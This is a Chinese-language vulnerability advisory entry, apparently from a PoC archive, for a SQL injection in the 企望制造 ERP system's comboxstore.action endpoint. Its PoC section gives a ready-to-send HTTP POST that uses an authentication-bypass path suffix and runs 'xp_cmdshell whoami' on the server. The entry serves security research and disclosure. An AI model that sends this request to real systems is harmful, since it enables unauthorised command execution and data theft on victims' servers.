---
title: 企望制造ERP系统 comboxstore SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 企望制造ERP系统
published: '2022-09-02'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c73c1be3-a544-4e1c-bd95-235c36f2a7f6
biupoc_url: https://poc.biu.life/ti/GkToEg0dmSFx1BcuxN3rSd6JGToTPnqeZ0xfKOESWar43ZBeyUUGcC1fxa37ash17sgUSXCm03bfdjHE48Rws2x6xaEFF0EzDfg8Jw
references: []
---

# 企望制造ERP系统 comboxstore SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GkToEg0dmSFx1BcuxN3rSd6JGToTPnqeZ0xfKOESWar43ZBeyUUGcC1fxa37ash17sgUSXCm03bfdjHE48Rws2x6xaEFF0EzDfg8Jw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：企望制造ERP系统
- **收录日期**：2022-09-02
- **PoC 状态**：Public

## 描述

企望互联网ERP系统融汇行业先进管理理念，凝聚一千多家包装印刷企业管理精华，针对纸箱、纸板、彩箱彩盒、造纸、蜂窝、纸护角、铝箔、纸管、EPS等企业提供专业的管理方案。企望互联网ERP由科技团队潜心专研、开发、拥有自主知识产权。企望科技致力于提高包装印刷企业效率、减少失误，规范管理流程，达到复杂的事情简单化，简单的事情流程化，流程的事情定量化，定量的事情信息化， 终实现企业管理精细化。企望EDR系统存在sql注入漏洞，攻击者可通过此漏洞获取敏感信息，并能进一步利用获取到系统权限。

## PoC

```http
POST /mainFunctions/comboxstore.action;cookieLogin.action HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 41

comboxsql=exec%20xp_cmdshell%20'whoami'
```

独立文件：[`pocs/2022/2022_企望制造erp系统-comboxstore-sql注入漏洞.http`](../../pocs/2022/2022_企望制造erp系统-comboxstore-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c73c1be3-a544-4e1c-bd95-235c36f2a7f6
- 无
